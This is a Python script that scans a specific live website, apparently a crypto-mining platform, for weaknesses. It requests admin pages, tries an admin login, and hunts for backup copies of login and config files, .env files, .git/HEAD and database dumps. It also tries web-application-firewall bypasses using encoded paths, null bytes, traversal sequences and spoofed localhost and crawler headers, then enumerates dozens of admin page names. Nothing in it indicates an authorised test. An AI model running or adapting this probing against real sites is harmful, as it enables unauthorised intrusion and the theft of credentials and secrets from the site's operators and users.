import requests, urllib.parse, concurrent.futures
BASE='https://mining.aipopo.click'
s=requests.Session()

def one(method,path,headers=None,data=None,allow_redirects=True):
    try:
        r=s.request(method,BASE+path,headers=headers or {},data=data,timeout=15,allow_redirects=allow_redirects)
        return r.status_code,len(r.content),r.headers.get('location',''),r.text[:120].replace('\n',' ')
    except Exception as e:return -1,0,'',str(e)[:100]

print('BASELINE')
for m,p,h,d in [('GET','/admin/',None,None),('GET','/admin/login.php',None,None),('POST','/admin/login.php',None,{'username':'admin','password':'x'}),('GET','/admin/users.php',None,None),('GET','/admin/withdrawals.php',None,None),('GET','/admin/deposits.php',None,None),('GET','/admin/settings.php',None,None)]:
 print(m,p,one(m,p,h,d,False))

print('BACKUP_WAF')
paths=['/admin/login.php.bak','/admin/login.php.old','/admin/login.php~','/admin/login.php.swp','/admin/login.php.save','/admin/login.php.orig','/admin/login.php.backup','/admin/login.php.bak2','/admin/login.php.tmp','/admin/login.php.txt','/admin/login.php.phps','/admin/login.php.inc','/admin/login.php.html','/admin/config.php.bak','/admin/config.php.txt','/admin/.env','/admin/.env.bak','/admin/.env.txt','/admin/index.php.bak','/admin/index.php.old','/admin/index.php~','/admin/index.php.save','/admin/index.php.orig','/admin/index.php.backup']
for p in paths: print(p,one('GET',p,allow_redirects=False))

print('WAF_BYPASSES')
variants=['/admin/login.php.bak','/admin/login.php%2ebak','/admin/login.php%252ebak','/admin/login.php.b%61k','/admin/login.php.%62ak','/admin/login.php.b%61%6b','/admin/login.php.BAK','/admin/login.php.bak/','/admin/login.php.bak%20','/admin/login.php.bak%09','/admin/login.php.bak?x=1','/admin/login.php%3fbak','/admin/login.php;.bak','/admin//login.php.bak','//admin/login.php.bak','/admin/./login.php.bak','/admin/x/../login.php.bak','/admin/%2e/login.php.bak','/%61dmin/login.php.bak','/admin/login.php%00.bak','/admin/login.php.bak%00','/admin/login.php.bak/.','/admin/login.php.bak/..;/']
headersets=[{}, {'X-Forwarded-For':'127.0.0.1'},{'X-Real-IP':'127.0.0.1'},{'User-Agent':'Baiduspider'},{'X-Forwarded-For':'127.0.0.1','X-Real-IP':'127.0.0.1','User-Agent':'Googlebot'}]
for p in variants:
 for h in headersets[:2]:
  st=one('GET',p,headers=h,allow_redirects=False)
  if not (st[0]==403 and st[1]==1200) or p.endswith('.bak') and h:
   print(p,h,st)
for h in headersets:
 print('HDR',h,one('GET','/admin/login.php.bak',headers=h,allow_redirects=False))
print('POST_BAK',one('POST','/admin/login.php.bak',data={'x':'1'},allow_redirects=False))

print('ROOT_FILES')
files=['/install.php','/setup.php','/init.php','/seed.php','/migrate.php','/database.sql','/database.sqlite','/mining.db','/database.db','/data.db','/app.db','/admin.sql','/schema.sql','/backup.sql','/backup.zip','/www.zip','/admin.zip','/api.sql','/api.zip','/composer.json','/README.md','/.env','/.git/HEAD','/api/index.php','/api/config.php','/api/.env','/api/composer.json']
for p in files: print(p,one('GET',p,allow_redirects=False))

print('ADMIN_PAGES')
names='index users user users_list withdrawals withdraw deposits deposit settings setting logout login dashboard admin admins records logs reports report stats statistics config api ajax actions action export import profile password reset forgot gift gifts bonus invite invites team teams nodes miners plans orders transactions bank banks wallets finance finance_list notices notice system update test debug info phpinfo upload uploads cron tasks'.split()
for n in names:
 p='/admin/'+n+'.php'; st=one('GET',p,allow_redirects=False)
 if st[0]!=404: print(p,st)